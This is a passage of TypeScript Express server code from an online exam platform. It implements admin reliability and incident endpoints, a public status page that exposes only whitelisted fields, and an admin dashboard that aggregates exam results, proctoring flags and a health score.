  const avgResponseMs = apiLatencies.length ? Math.round(apiLatencies.reduce((a, b) => a + b, 0) / apiLatencies.length) : null;

  res.json({
    overallStatus,
    uptimePct24h: Math.round(uptimePct24h * 100) / 100,
    avgResponseMs,
    activeIncidents: listIncidents().filter((i) => i.status !== "resolved").length,
    lastUpdated: recent.length ? recent[recent.length - 1].at : null,
  });
});

app.get("/api/admin/reliability/subsystems", requirePermission("system.reliability_view"), async (_req, res) => {
  const nowIso = new Date().toISOString();
  const since5min = new Date(Date.now() - 5 * 60 * 1000).toISOString();
  const since24h = new Date(Date.now() - 24 * 3600 * 1000).toISOString();
  const today = nowIso.slice(0, 10);
  const date30dAgo = new Date(Date.now() - 30 * 86_400_000).toISOString().slice(0, 10);
  const incidents = listIncidents();

  const out = [];
  for (const subsystem of RELIABILITY_SUBSYSTEMS) {
    const recent = await reliabilityStore.forWindow(subsystem, since5min, nowIso);
    const latest = recent[recent.length - 1] ?? null;

    const day = await reliabilityStore.forWindow(subsystem, since24h, nowIso);
    const latencies = day.map((s) => s.avgLatencyMs).filter((v): v is number => v != null);
    const avgResponseMs = latencies.length ? Math.round(latencies.reduce((a, b) => a + b, 0) / latencies.length) : null;

    const rollups = await reliabilityRollupStore.forWindow(subsystem, date30dAgo, today);
    const uptimePct30d = rollups.length ? rollups.reduce((a, r) => a + r.uptimePct, 0) / rollups.length : 100;

    const lastIncident = incidents.find((i) => i.subsystem === subsystem) ?? null;

    out.push({
      subsystem, status: latest?.status ?? "operational",
      uptimePct30d: Math.round(uptimePct30d * 100) / 100,
      avgResponseMs,
      lastIncidentAt: lastIncident?.openedAt ?? null,
      lastCheckedAt: latest?.at ?? null,
    });
  }
  res.json({ subsystems: out });
});

const UPTIME_RANGE_DAYS: Record<string, number> = { "24h": 1, "7d": 7, "30d": 30, "90d": 90, "365d": 365 };
app.get("/api/admin/reliability/uptime", requirePermission("system.reliability_view"), async (req, res) => {
  const range = typeof req.query.range === "string" && req.query.range in UPTIME_RANGE_DAYS ? req.query.range : "30d";
  const subsystem = typeof req.query.subsystem === "string" && (RELIABILITY_SUBSYSTEMS as readonly string[]).includes(req.query.subsystem)
    ? (req.query.subsystem as ReliabilitySubsystemKey) : null;
  const incidents = listIncidents();

  if (range === "24h") {
    const since = new Date(Date.now() - 24 * 3600 * 1000).toISOString();
    const samples = await reliabilityStore.forWindow(subsystem, since, new Date().toISOString());
    const byHour = new Map<string, typeof samples>();
    for (const s of samples) {
      const hour = s.at.slice(0, 13);
      (byHour.get(hour) ?? byHour.set(hour, []).get(hour)!).push(s);
    }
    const bars = [...byHour.entries()].sort(([a], [b]) => a.localeCompare(b)).map(([hour, hourSamples]) => {
      const agg = aggregateDailyRollup(hourSamples);
      return { period: `${hour}:00`, uptimePct: Math.round(agg.uptimePct * 100) / 100, avgLatencyMs: agg.avgLatencyMs, requestCount: agg.requestCount, incidents: 0 };
    });
    return res.json({ range, bars });
  }

  const today = new Date().toISOString().slice(0, 10);
  const fromDate = new Date(Date.now() - UPTIME_RANGE_DAYS[range] * 86_400_000).toISOString().slice(0, 10);
  const rollups = await reliabilityRollupStore.forWindow(subsystem, fromDate, today);
  const byDate = new Map<string, typeof rollups>();
  for (const r of rollups) (byDate.get(r.date) ?? byDate.set(r.date, []).get(r.date)!).push(r);

  // Emit one bar per calendar day in the range — including days with no rollup
  // data at all — so the timeline renders as a continuous strip (matching a
  // standard status-page uptime history) instead of silently collapsing gaps.
  const bars: { period: string; uptimePct: number | null; avgLatencyMs: number | null; requestCount: number; incidents: number }[] = [];
  for (let d = new Date(`${fromDate}T00:00:00.000Z`); d.getTime() <= new Date(`${today}T00:00:00.000Z`).getTime(); d.setUTCDate(d.getUTCDate() + 1)) {
    const date = d.toISOString().slice(0, 10);
    const dayRollups = byDate.get(date);
    const dayIncidents = incidents.filter((i) => i.openedAt.slice(0, 10) === date && (!subsystem || i.subsystem === subsystem));
    if (!dayRollups || dayRollups.length === 0) {
      bars.push({ period: date, uptimePct: null, avgLatencyMs: null, requestCount: 0, incidents: dayIncidents.length });
      continue;
    }
    const totalSamples = dayRollups.reduce((a, r) => a + r.sampleCount, 0);
    const uptimePct = totalSamples ? dayRollups.reduce((a, r) => a + r.uptimePct * r.sampleCount, 0) / totalSamples : 100;
    const latencies = dayRollups.map((r) => r.avgLatencyMs).filter((v): v is number => v != null);
    bars.push({
      period: date, uptimePct: Math.round(uptimePct * 100) / 100,
      avgLatencyMs: latencies.length ? Math.round(latencies.reduce((a, b) => a + b, 0) / latencies.length) : null,
      requestCount: dayRollups.reduce((a, r) => a + r.requestCount, 0), incidents: dayIncidents.length,
    });
  }
  res.json({ range, bars });
});

const RESPONSE_TIME_RANGE_DAYS: Record<string, number> = { "1h": 1 / 24, "24h": 1, "7d": 7, "30d": 30 };
app.get("/api/admin/reliability/response-time", requirePermission("system.reliability_view"), async (req, res) => {
  const range = typeof req.query.range === "string" && req.query.range in RESPONSE_TIME_RANGE_DAYS ? req.query.range : "24h";
  const since = new Date(Date.now() - RESPONSE_TIME_RANGE_DAYS[range] * 86_400_000).toISOString();
  const samples = await reliabilityStore.forWindow("api", since, new Date().toISOString());
  const points = samples.filter((s) => s.avgLatencyMs != null)
    .map((s) => ({ at: s.at, avg: s.avgLatencyMs, min: s.minLatencyMs, max: s.maxLatencyMs, p95: s.p95LatencyMs, p99: s.p99LatencyMs }));
  const avgs = points.map((p) => p.avg).filter((v): v is number => v != null);
  const mins = points.map((p) => p.min).filter((v): v is number => v != null);
  const maxs = points.map((p) => p.max).filter((v): v is number => v != null);
  const p95s = points.map((p) => p.p95).filter((v): v is number => v != null);
  const p99s = points.map((p) => p.p99).filter((v): v is number => v != null);
  res.json({
    range, points,
    summary: {
      avg: avgs.length ? Math.round(avgs.reduce((a, b) => a + b, 0) / avgs.length) : null,
      min: mins.length ? Math.min(...mins) : null,
      max: maxs.length ? Math.max(...maxs) : null,
      p95: p95s.length ? Math.round(p95s.reduce((a, b) => a + b, 0) / p95s.length) : null,
      p99: p99s.length ? Math.round(p99s.reduce((a, b) => a + b, 0) / p99s.length) : null,
    },
  });
});

app.get("/api/admin/reliability/live", requirePermission("system.reliability_view"), async (_req, res) => {
  const since2min = new Date(Date.now() - 2 * 60 * 1000).toISOString();
  const recent = await reliabilityStore.forWindow("api", since2min, new Date().toISOString());
  const latest = recent[recent.length - 1] ?? null;
  res.json({
    ...getLiveMetrics(),
    requestsLastMinute: latest?.requestCount ?? 0,
    errorRatePct: latest && latest.requestCount ? Math.round((latest.errorCount / latest.requestCount) * 10000) / 100 : 0,
    jobs: jobStatuses(),
  });
});

app.get("/api/admin/reliability/score", requirePermission("system.reliability_view"), async (_req, res) => {
  const today = new Date().toISOString().slice(0, 10);
  const date30dAgo = new Date(Date.now() - 30 * 86_400_000).toISOString().slice(0, 10);

  let uptimeSum = 0;
  for (const s of SCORED_SUBSYSTEMS) {
    const rollups = await reliabilityRollupStore.forWindow(s, date30dAgo, today);
    uptimeSum += rollups.length ? rollups.reduce((a, r) => a + r.uptimePct, 0) / rollups.length : 100;
  }
  const uptimePct30d = uptimeSum / SCORED_SUBSYSTEMS.length;

  const since24h = new Date(Date.now() - 24 * 3600 * 1000).toISOString();
  const p95s = (await reliabilityStore.forWindow("api", since24h, new Date().toISOString())).map((s) => s.p95LatencyMs).filter((v): v is number => v != null);
  const p95LatencyMs = p95s.length ? p95s.reduce((a, b) => a + b, 0) / p95s.length : null;

  const since30d = new Date(Date.now() - 30 * 86_400_000).toISOString();
  const resolved30d = listIncidents().filter((i) => i.status === "resolved" && i.resolvedAt && i.resolvedAt >= since30d);
  const resolutionMinutes = resolved30d.map((i) => (new Date(i.resolvedAt!).getTime() - new Date(i.openedAt).getTime()) / 60_000);
  const avgResolutionMinutes = resolutionMinutes.length ? resolutionMinutes.reduce((a, b) => a + b, 0) / resolutionMinutes.length : null;
  const lostAttempts30d = resolved30d.reduce((a, i) => a + (i.impact?.attemptsLost ?? 0), 0);

  res.json(computeReliabilityScore({
    uptimePct30d, p95LatencyMs, targetP95Ms: Number(process.env.RELIABILITY_TARGET_P95_MS ?? 500),
    avgResolutionMinutes, targetResolutionMinutes: Number(process.env.RELIABILITY_TARGET_RESOLUTION_MIN ?? 30),
    lostAttempts30d,
  }));
});

const INCIDENT_RANGE_DAYS: Record<string, number> = { "7d": 7, "30d": 30, "90d": 90, year: 365 };
app.get("/api/admin/reliability/incidents", requirePermission("system.reliability_view"), (req, res) => {
  const range = typeof req.query.range === "string" ? req.query.range : null;
  let incidents = listIncidents();
  if (range === "today") {
    const today = new Date().toISOString().slice(0, 10);
    incidents = incidents.filter((i) => i.openedAt.slice(0, 10) === today);
  } else if (range === "yesterday") {
    const y = new Date(Date.now() - 86_400_000).toISOString().slice(0, 10);
    incidents = incidents.filter((i) => i.openedAt.slice(0, 10) === y);
  } else if (range && range in INCIDENT_RANGE_DAYS) {
    const cutoff = new Date(Date.now() - INCIDENT_RANGE_DAYS[range] * 86_400_000).toISOString();
    incidents = incidents.filter((i) => i.openedAt >= cutoff);
  }
  res.json({ incidents });
});

app.get("/api/admin/reliability/incidents.csv", requirePermission("system.reliability_view"), (_req, res) => {
  const rows = listIncidents().map((i) => [
    i.id, i.title, i.subsystem, i.severity, i.status, i.openedAt, i.resolvedAt ?? "",
    i.resolvedAt ? Math.round((new Date(i.resolvedAt).getTime() - new Date(i.openedAt).getTime()) / 60_000) : "",
    i.autoResolved ? "auto" : "manual",
    i.impact?.affectedExamIds.length ?? 0, i.impact?.studentsAffected ?? 0, i.impact?.attemptsLost ?? 0, i.impact?.examIntegrityVerdict ?? "",
  ]);
  sendCsv(res, "reliability-incidents.csv", toCsv(
    ["ID", "Title", "Subsystem", "Severity", "Status", "Opened", "Resolved", "DurationMinutes", "ResolutionType", "AffectedExams", "StudentsAffected", "LostAttempts", "IntegrityVerdict"],
    rows));
});

app.get("/api/admin/reliability/incidents/:id", requirePermission("system.reliability_view"), (req, res) => {
  const incident = getIncident(String(req.params.id));
  if (!incident) return res.status(404).json({ error: "Incident not found." });
  res.json({ incident });
});

app.post("/api/admin/reliability/incidents/:id/resolve", requirePermission("system.reliability_manage"), async (req, res) => {
  const actor = currentUser(req)!;
  const incident = await manuallyResolveIncident(String(req.params.id), RELIABILITY_DEPS(), actor.name);
  if (!incident) return res.status(404).json({ error: "Incident not found or already resolved." });
  await recordAudit(req, "incident.resolved_manually", incident.title);
  res.json({ incident });
});

app.post("/api/admin/reliability/run-now", requirePermission("system.reliability_manage"), async (req, res) => {
  const result = await runHealthCheckSweep(RELIABILITY_DEPS());
  await recordAudit(req, "reliability.run_now", `Manual health check (${result.opened.length} opened, ${result.resolved.length} resolved)`);
  res.json(result);
});

function reliabilityImpactLines(incident: ReliabilityIncident): string[] {
  const impact = incident.impact;
  if (!impact) return [];
  return [
    `Affected exams: ${impact.affectedExamIds.length}, students affected: ${impact.studentsAffected}`,
    `Auto-recovered: ${impact.attemptsAutoRecovered}, manual review needed: ${impact.attemptsRequiringManualRecovery}, lost: ${impact.attemptsLost}`,
    `Integrity verdict: ${impact.examIntegrityVerdict} — ${impact.examIntegrityBasis}`,
  ];
}

app.post("/api/admin/reliability/incidents/:id/ai-summary", requirePermission("system.reliability_manage"), async (req, res) => {
  if (!aiEnabled()) return res.status(503).json({ error: "AI is not configured. Set ANTHROPIC_API_KEY or AI_BASE_URL+AI_API_KEY on the server." });
  const incident = getIncident(String(req.params.id));
  if (!incident) return res.status(404).json({ error: "Incident not found." });
  const summary = [
    `Incident: ${incident.title} (${incident.severity})`,
    `Subsystem: ${incident.subsystem}`,
    `Opened: ${incident.openedAt}`, `Resolved: ${incident.resolvedAt ?? "still open"}`,
    ...reliabilityImpactLines(incident),
  ].join("\n");
  try {
    res.json(await narrateTrend(summary));
  } catch (e) {
    logger.error({ err: String(e) }, "incident AI summary failed");
    res.status(502).json({ error: "Couldn't reach the AI service right now — please try again." });
  }
});

app.post("/api/admin/reliability/ai-insights", requirePermission("system.reliability_manage"), async (_req, res) => {
  if (!aiEnabled()) return res.status(503).json({ error: "AI is not configured. Set ANTHROPIC_API_KEY or AI_BASE_URL+AI_API_KEY on the server." });
  const since30d = new Date(Date.now() - 30 * 86_400_000).toISOString();
  const resolved30d = listIncidents().filter((i) => i.status === "resolved" && i.resolvedAt && i.resolvedAt >= since30d);
  const lostTotal = resolved30d.reduce((a, i) => a + (i.impact?.attemptsLost ?? 0), 0);
  const today = new Date().toISOString().slice(0, 10);
  const date30dAgo = since30d.slice(0, 10);
  let uptimeSum = 0;
  for (const s of SCORED_SUBSYSTEMS) {
    const rollups = await reliabilityRollupStore.forWindow(s, date30dAgo, today);
    uptimeSum += rollups.length ? rollups.reduce((a, r) => a + r.uptimePct, 0) / rollups.length : 100;
  }
  const avgUptime = uptimeSum / SCORED_SUBSYSTEMS.length;
  const summary = [
    `Trailing 30 days: ${resolved30d.length} incident(s) resolved.`,
    `Average subsystem uptime: ${avgUptime.toFixed(2)}%.`,
    `Total exam attempts lost across all incidents: ${lostTotal}.`,
    ...resolved30d.map((i) => `- ${i.title} (${i.subsystem}, ${i.severity}): opened ${i.openedAt}, resolved ${i.resolvedAt}, ${i.impact?.attemptsLost ?? 0} lost attempt(s).`),
  ].join("\n");
  try {
    res.json(await narrateTrend(summary));
  } catch (e) {
    logger.error({ err: String(e) }, "reliability AI insights failed");
    res.status(502).json({ error: "Couldn't reach the AI service right now — please try again." });
  }
});

// ---- Public Status Page — no auth. Shows only what the spec allows: overall
// status, uptime %, per-subsystem status, and incident history. Deliberately
// separate endpoints (not the admin ones with a "public mode" flag) so a
// future change to the admin routes can't accidentally leak internal
// diagnostics, latency numbers, the reliability score, or exam/student impact
// data onto an unauthenticated page — toPublicIncident() whitelists fields
// explicitly rather than spreading the full incident object. ----
app.get("/api/status/summary", async (_req, res) => {
  const nowIso = new Date().toISOString();
  const since5min = new Date(Date.now() - 5 * 60 * 1000).toISOString();
  const today = nowIso.slice(0, 10);
  const date30dAgo = new Date(Date.now() - 30 * 86_400_000).toISOString().slice(0, 10);

  const recent = await reliabilityStore.forWindow(null, since5min, nowIso);
  const latestBySubsystem = new Map<string, (typeof recent)[number]>();
  for (const s of recent) latestBySubsystem.set(s.subsystem, s);
  const statuses = SCORED_SUBSYSTEMS.map((s) => latestBySubsystem.get(s)?.status ?? "operational");
  const overallStatus = statuses.includes("down") ? "down" : statuses.includes("degraded") ? "degraded" : "operational";

  const subsystems = [];
  let uptimeSum = 0;
  for (const s of SCORED_SUBSYSTEMS) {
    const rollups = await reliabilityRollupStore.forWindow(s, date30dAgo, today);
    const uptimePct30d = rollups.length ? rollups.reduce((a, r) => a + r.uptimePct, 0) / rollups.length : 100;
    uptimeSum += uptimePct30d;
    subsystems.push({ subsystem: subsystemLabel(s), status: latestBySubsystem.get(s)?.status ?? "operational", uptimePct30d: Math.round(uptimePct30d * 100) / 100 });
  }

  res.json({
    overallStatus,
    uptimePct30d: Math.round((uptimeSum / SCORED_SUBSYSTEMS.length) * 100) / 100,
    activeIncidents: listIncidents().filter((i) => i.status !== "resolved").length,
    subsystems,
    lastUpdated: recent.length ? recent[recent.length - 1].at : null,
  });
});

app.get("/api/status/incidents", (_req, res) => {
  res.json({ incidents: listIncidents().slice(0, 50).map(toPublicIncident) });
});

app.get("/api/status/uptime", async (req, res) => {
  const range = typeof req.query.range === "string" && req.query.range in UPTIME_RANGE_DAYS ? req.query.range : "90d";
  const today = new Date().toISOString().slice(0, 10);
  const fromDate = new Date(Date.now() - UPTIME_RANGE_DAYS[range] * 86_400_000).toISOString().slice(0, 10);

  const perDate = new Map<string, number[]>();
  for (const s of SCORED_SUBSYSTEMS) {
    const rollups = await reliabilityRollupStore.forWindow(s, fromDate, today);
    for (const r of rollups) (perDate.get(r.date) ?? perDate.set(r.date, []).get(r.date)!).push(r.uptimePct);
  }
  const bars = [...perDate.entries()].sort(([a], [b]) => a.localeCompare(b))
    .map(([date, pcts]) => ({ period: date, uptimePct: Math.round((pcts.reduce((a, b) => a + b, 0) / pcts.length) * 100) / 100 }));
  res.json({ range, bars });
});

// ---- admin: Dashboard (aggregated overview) ----
const questionsPerfCache = createTtlCache<{ skipRate: number; mostSkippedCount: number; subject: string }>(60_000);
app.get("/api/admin/dashboard", requirePermission("monitor.view"), async (req, res) => {
  const d = db.data!;
  const tenantId = currentTenantId(req);
  const candidateIds = new Set(d.users.filter((u) => u.role === "candidate" && u.tenantId === tenantId).map((u) => u.id));
  const regs = d.registrations.filter((r) => candidateIds.has(r.candidateId));
  const submitted = d.attempts.filter((a) => a.status === "submitted" && a.tenantId === tenantId && !examById(a.examId)?.practice);
  const grade = (s: number) => (s >= 80 ? "A" : s >= 70 ? "B" : s >= 60 ? "C" : s >= 50 ? "D" : "F");
  const monthKey = (iso: string) => { const x = new Date(iso); return `${x.getFullYear()}-${x.getMonth()}`; };

  // 12-month activity buckets.
  const nowD = new Date();
  const months: { key: string; label: string }[] = [];
  for (let i = 11; i >= 0; i--) {
    const x = new Date(nowD.getFullYear(), nowD.getMonth() - i, 1);
    months.push({ key: `${x.getFullYear()}-${x.getMonth()}`, label: x.toLocaleString(undefined, { month: "short" }) });
  }
  // Each attempt's month is worked out ONCE and counted, instead of re-reading every attempt's date for each of the 12 months.
  const countBy = <T,>(items: readonly T[], keyOf: (x: T) => string | null) => {
    const m = new Map<string, number>();
    for (const x of items) { const k = keyOf(x); if (k) m.set(k, (m.get(k) ?? 0) + 1); }
    return m;
  };
  const takenByMonth = countBy(d.attempts, (a) => (a.tenantId === tenantId ? monthKey(a.startedAt) : null));
  const createdByMonth = countBy(d.exams, (e) => (e.tenantId === tenantId ? monthKey(e.createdAt) : null));
  const passedByMonth = countBy(submitted, (a) => (a.passed && a.submittedAt ? monthKey(a.submittedAt) : null));
  const examActivity = months.map((m) => ({
    label: m.label,
    taken: takenByMonth.get(m.key) ?? 0,
    created: createdByMonth.get(m.key) ?? 0,
    passed: passedByMonth.get(m.key) ?? 0,
  }));

  // Month-over-month completion growth.
  const thisKey = `${nowD.getFullYear()}-${nowD.getMonth()}`;
  const lastD = new Date(nowD.getFullYear(), nowD.getMonth() - 1, 1);
  const lastKey = `${lastD.getFullYear()}-${lastD.getMonth()}`;
  const subThis = submitted.filter((a) => a.submittedAt && monthKey(a.submittedAt) === thisKey).length;
  const subLast = submitted.filter((a) => a.submittedAt && monthKey(a.submittedAt) === lastKey).length;
  const growth = subLast === 0 ? (subThis > 0 ? 100 : 0) : Math.round(((subThis - subLast) / subLast) * 1000) / 10;

  const startOfToday = new Date(nowD.getFullYear(), nowD.getMonth(), nowD.getDate()).getTime();
  const examsToday = d.attempts.filter((a) => a.tenantId === tenantId && new Date(a.startedAt).getTime() >= startOfToday).length;

  const scores = submitted.map((a) => a.score ?? 0);
  const avgScore = scores.length ? Math.round(scores.reduce((p, c) => p + c, 0) / scores.length) : 0;
  const confirmed = regs.filter((r) => r.approval === "confirmed").length;
  const completionRate = confirmed ? Math.round((regs.filter((r) => r.status === "submitted").length / confirmed) * 100) : 0;

  const tenantExamsNonPractice = d.exams.filter((e) => !e.practice && e.tenantId === tenantId);
  const subjectPerformance = tenantExamsNonPractice
    .map((e) => {
      const ax = submitted.filter((a) => a.examId === e.id);
      const s = ax.map((a) => a.score ?? 0);
      const n = ax.length || 1;
      const pct = (f: (sc: number) => boolean) => Math.round((s.filter(f).length / n) * 100);
      return {
        title: e.title, code: e.code, attempts: ax.length,
        avgScore: s.length ? Math.round(s.reduce((p, c) => p + c, 0) / s.length) : 0,
        passRate: ax.length ? Math.round((ax.filter((a) => a.passed).length / ax.length) * 100) : 0,
        // Distribution of scores into bands → segmented bar.
        bands: {
          excellent: pct((x) => x >= 80),
          good: pct((x) => x >= 60 && x < 80),
          average: pct((x) => x >= 40 && x < 60),
          poor: pct((x) => x < 40),
        },
      };
    })
    .sort((a, b) => b.attempts - a.attempts)
    .slice(0, 6);

  const recentSlice = [...submitted]
    .sort((a, b) => newestFirst(a.submittedAt, b.submittedAt))
    .slice(0, 8);
  const liveAttempts = d.attempts.filter((a) => a.status === "in_progress" && a.tenantId === tenantId);
  const dashEvMap = await proctorStore.forAttempts([...recentSlice.map((a) => a.id), ...liveAttempts.map((a) => a.id)]);
  const dashAnsMap = await answerStore.forAttempts(recentSlice.map((a) => a.id));
  const recentResults = recentSlice
    .map((a) => {
      const u = d.users.find((x) => x.id === a.candidateId);
      const exam = examById(a.examId);
      const secs = a.submittedAt ? Math.max(0, Math.round((new Date(a.submittedAt).getTime() - new Date(a.startedAt).getTime()) / 1000)) : 0;
      const pending = a.gradingStatus === "pending_review";
      const totalQuestions = d.questions.filter((q) => q.examId === a.examId).length;
      const correctCount = (dashAnsMap.get(a.id) ?? []).filter((an) => an.correct === true).length;
      return {
        attemptId: a.id, name: u?.name ?? "Candidate", studentId: a.candidateId.slice(-6).toUpperCase(),
        examTitle: exam?.title ?? "Examination", score: a.score ?? 0, grade: pending ? "—" : grade(a.score ?? 0),
        timeSpent: `${String(Math.floor(secs / 60)).padStart(2, "0")}:${String(secs % 60).padStart(2, "0")}`,
        submittedAt: a.submittedAt, status: pending ? "pending" : a.passed ? "passed" : "failed",
        integrity: scoreOf(cleanEvents(dashEvMap.get(a.id) ?? [], a.submittedAt)), correctCount, totalQuestions,
      };
    });

  const flaggedLive = liveAttempts.filter((a) => (dashEvMap.get(a.id) ?? []).some((e) => e.severity !== "info")).length;

  const nowMs = nowD.getTime();

  // ---- Live exams monitoring: in-progress attempts grouped by exam ----
  const liveByExam = new Map<string, typeof liveAttempts>();
  for (const a of liveAttempts) {
    const arr = liveByExam.get(a.examId) ?? [];
    arr.push(a);
    liveByExam.set(a.examId, arr);
  }
  const liveExams = [...liveByExam.entries()]
    .map(([examId, ax]) => {
      const exam = examById(examId);
      const starts = ax.map((a) => new Date(a.startedAt).getTime());
      const earliestStart = Math.min(...starts);
      const dur = exam?.durationMinutes ?? ax[0].durationMinutes ?? 60;
      const soonestDeadline = Math.min(...ax.map((a) => new Date(a.startedAt).getTime() + (a.durationMinutes || dur) * 60000));
      return {
        examId,
        title: exam?.title ?? "Examination",
        code: exam?.code ?? "",
        students: ax.length,
        minutesLeft: Math.max(0, Math.round((soonestDeadline - nowMs) / 60000)),
        startAt: new Date(earliestStart).toISOString(),
        endAt: new Date(earliestStart + dur * 60000).toISOString(),
        flagged: ax.filter((a) => (dashEvMap.get(a.id) ?? []).some((e) => e.severity !== "info")).length,
      };
    })
    .sort((a, b) => a.minutesLeft - b.minutesLeft)
    .slice(0, 6);

  // ---- Questions performance: skip rate + most-skipped subject (bounded scan) ----
  // History over the last 150 results, so it is reused for a minute (loading those answers is the slowest part of this page).
  let questionsPerf = questionsPerfCache.get(tenantId ?? "");
  if (!questionsPerf) {
    const perfIds = submitted.slice(-150).map((a) => a.id);
    const perfAns = await answerStore.forAttempts(perfIds);
    let totalAns = 0, blankAns = 0;
    const skipByQ = new Map<string, number>();
    for (const arr of perfAns.values()) {
      for (const an of arr) {
        totalAns++;
        if (!an.value || String(an.value).trim() === "") {
          blankAns++;
          skipByQ.set(an.questionId, (skipByQ.get(an.questionId) ?? 0) + 1);
        }
      }
    }
    let topSkip: { count: number; subject: string } | null = null;
    for (const [qid, count] of skipByQ) {
      if (topSkip && count <= topSkip.count) continue;
      const q = d.questions.find((x) => x.id === qid);
      topSkip = { count, subject: q ? examById(q.examId)?.title ?? "—" : "—" };
    }
    questionsPerf = {
      skipRate: totalAns ? Math.round((blankAns / totalAns) * 100) : 0,
      mostSkippedCount: topSkip?.count ?? 0,
      subject: topSkip?.subject ?? "—",
    };
    questionsPerfCache.set(tenantId ?? "", questionsPerf);
  }

  // ---- Proctoring: attempts with at least one non-info event (recent + live window) ----
  const cheatingDetected = [...dashEvMap.values()].filter((evs) => evs.some((e) => e.severity !== "info")).length;

  // ---- Result overview: each candidate's best score, banded ----
  const bestByCand = new Map<string, number>();
  for (const a of submitted) {
    const sc = a.score ?? 0;
    const prev = bestByCand.get(a.candidateId);
    if (prev === undefined || sc > prev) bestByCand.set(a.candidateId, sc);
  }
  const bestScores = [...bestByCand.values()];
  const topCount = bestScores.filter((s) => s >= 80).length;
  const failCount = bestScores.filter((s) => s < 50).length;
  const avgCount = bestScores.length - topCount - failCount;
  const totalStudents = bestScores.length;
  const bandPct = (n: number) => (totalStudents ? Math.round((n / totalStudents) * 100) : 0);
  const resultOverview = {
    totalStudents,
    avgCgpa: Math.round((avgScore / 100) * 5 * 100) / 100,
    cgpaTrend: growth,
    bands: {
      top: { count: topCount, pct: bandPct(topCount) },
      average: { count: avgCount, pct: bandPct(avgCount) },
      fail: { count: failCount, pct: bandPct(failCount) },
    },
  };

  // ---- Upcoming exams: future-scheduled class assignments, PLUS any exam
  // scheduled directly on the Scheduler page (exam.availableFrom) that isn't
  // already covered by a class assignment. These are two independent
  // scheduling paths — this card used to only look at the first, so an exam
  // scheduled via the Scheduler (the more prominent of the two) never showed
  // up here at all.
  const tenantClasses = d.classes.filter((c) => c.tenantId === tenantId);
  const classScheduledExamIds = new Set(
    tenantClasses.flatMap((c) =>
      c.assignments.filter((a) => a.scheduledStart && new Date(a.scheduledStart).getTime() > nowMs).map((a) => a.examId),
    ),
  );
  const upcomingFromClasses = tenantClasses.flatMap((c) =>
    c.assignments
      .filter((a) => a.scheduledStart && new Date(a.scheduledStart).getTime() > nowMs)
      .map((a) => {
        const exam = examById(a.examId);
        return {
          examId: a.examId,
          subject: exam?.title ?? "Examination",
          className: c.name,
          scheduledStart: a.scheduledStart!,
          durationMinutes: exam?.durationMinutes ?? 0,
          candidates: c.memberIds.length,
          msLeft: new Date(a.scheduledStart!).getTime() - nowMs,
        };
      }),
  );
  const upcomingFromScheduler = d.exams
    .filter((e) => e.tenantId === tenantId && e.status === "published" && e.availableFrom && new Date(e.availableFrom).getTime() > nowMs && !classScheduledExamIds.has(e.id))
    .map((e) => ({
      examId: e.id,
      subject: e.title,
      className: e.enrollment === "open" ? "All candidates" : "Assigned candidates",
      scheduledStart: e.availableFrom!,
      durationMinutes: e.durationMinutes,
      candidates: d.registrations.filter((r) => r.examId === e.id).length,
      msLeft: new Date(e.availableFrom!).getTime() - nowMs,
    }));
  const upcomingExams = [...upcomingFromClasses, ...upcomingFromScheduler]
    .sort((a, b) => a.msLeft - b.msLeft)
    .slice(0, 6);

  // ---- Insights (hoisted so the health score can reuse them) ----
  const pendingReviews = d.attempts.filter((a) => a.gradingStatus === "pending_review" && a.tenantId === tenantId).length;
  const passRate = submitted.length ? Math.round((submitted.filter((a) => a.passed).length / submitted.length) * 100) : 0;

  // ---- Academic insights: weakest / strongest subjects (real per-exam history) ----
  const subjectStats = tenantExamsNonPractice
    .map((e) => {
      const ax = submitted.filter((a) => a.examId === e.id);
      const s = ax.map((a) => a.score ?? 0);
      return {
        examId: e.id, title: e.title, code: e.code, attempts: ax.length,
        avgScore: s.length ? Math.round(s.reduce((p, c) => p + c, 0) / s.length) : 0,
        passRate: ax.length ? Math.round((ax.filter((a) => a.passed).length / ax.length) * 100) : 0,
      };
    })
    .filter((x) => x.attempts > 0);
  const weakestSubjects = [...subjectStats].sort((a, b) => a.passRate - b.passRate || a.avgScore - b.avgScore).slice(0, 4);
  const strongestSubjects = [...subjectStats].sort((a, b) => b.passRate - a.passRate || b.avgScore - a.avgScore).slice(0, 4);

  // ---- Predicted outcomes: at-risk students + candidate-weighted forecast for upcoming exams ----
  const scoresByCand = new Map<string, number[]>();
  for (const a of submitted) {
    const arr = scoresByCand.get(a.candidateId) ?? [];
    arr.push(a.score ?? 0);
    scoresByCand.set(a.candidateId, arr);
  }
  let atRiskCount = 0;
  for (const arr of scoresByCand.values()) {
    if (arr.reduce((p, c) => p + c, 0) / arr.length < 50) atRiskCount++;
  }
  const examHistPass = (examId: string): number | null => {
    const ax = submitted.filter((a) => a.examId === examId);
    return ax.length ? ax.filter((a) => a.passed).length / ax.length : null;
  };
  let projWSum = 0, projWTot = 0;
  for (const u of upcomingExams) {
    const hp = examHistPass(u.examId);
    if (hp !== null && u.candidates > 0) { projWSum += hp * u.candidates; projWTot += u.candidates; }
  }
  const predicted = {
    atRiskCount,
    assessedStudents: scoresByCand.size,
    projectedPassRate: projWTot ? Math.round((projWSum / projWTot) * 100) : null,
    forecastCandidates: projWTot,
    trend: growth,
  };

  // ---- Institution health score: weighted blend of real operational signals (0–100) ----
  const integrityDenom = submitted.length + liveAttempts.length;
  const integrityScore = integrityDenom ? Math.max(0, Math.round((1 - cheatingDetected / integrityDenom) * 100)) : 100;
  const gradingScore = submitted.length ? Math.max(0, Math.round((1 - Math.min(1, pendingReviews / submitted.length)) * 100)) : 100;
  const completionScore = completionRate;
  const healthBreakdown = [
    { label: "Pass rate", value: passRate, weight: 35 },
    { label: "Integrity", value: integrityScore, weight: 25 },
    { label: "Grading throughput", value: gradingScore, weight: 20 },
    { label: "Completion", value: completionScore, weight: 20 },
  ];
  const healthScore = Math.round(healthBreakdown.reduce((p, c) => p + (c.value * c.weight) / 100, 0));
  const health = {
    score: healthScore,
    band: healthScore >= 80 ? "Healthy" : healthScore >= 60 ? "Fair" : "Needs attention",
    breakdown: healthBreakdown,
  };

  res.json({
    cards: {
      completionRate, completionGrowth: growth,
      activeStudents: candidateIds.size,
      questions: d.questions.filter((q) => q.tenantId === tenantId).length,
      examsToday,
    },
    examActivity,
    subjectPerformance,
    recentResults,
    insights: {
      totalExams: tenantExamsNonPractice.length,
      completed: submitted.length,
      pendingReviews,
      failed: submitted.filter((a) => a.passed === false).length,
      avgScore,
      passRate,
    },
    live: { sessions: liveAttempts.length, flagged: flaggedLive },
    liveExams,
    questionsPerf,
    proctoring: { cheatingDetected },
    resultOverview,
